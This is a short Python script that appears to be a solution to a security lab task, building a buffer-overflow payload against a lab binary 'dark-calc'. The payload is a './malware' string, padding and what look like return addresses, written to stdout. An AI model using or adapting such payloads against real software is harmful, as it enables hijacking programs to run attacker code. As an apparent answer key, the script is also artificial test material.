#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys

payload = b'./malware\x00AAAAAA\xe8\x0f\x80\x00\x10\x72\x00\x00\x6b\x1a\x40\x00\x00\x00\x00\x00\x80\x18\x40\x00\x00\x00\x00\x00'

sys.stdout.buffer.write(payload)
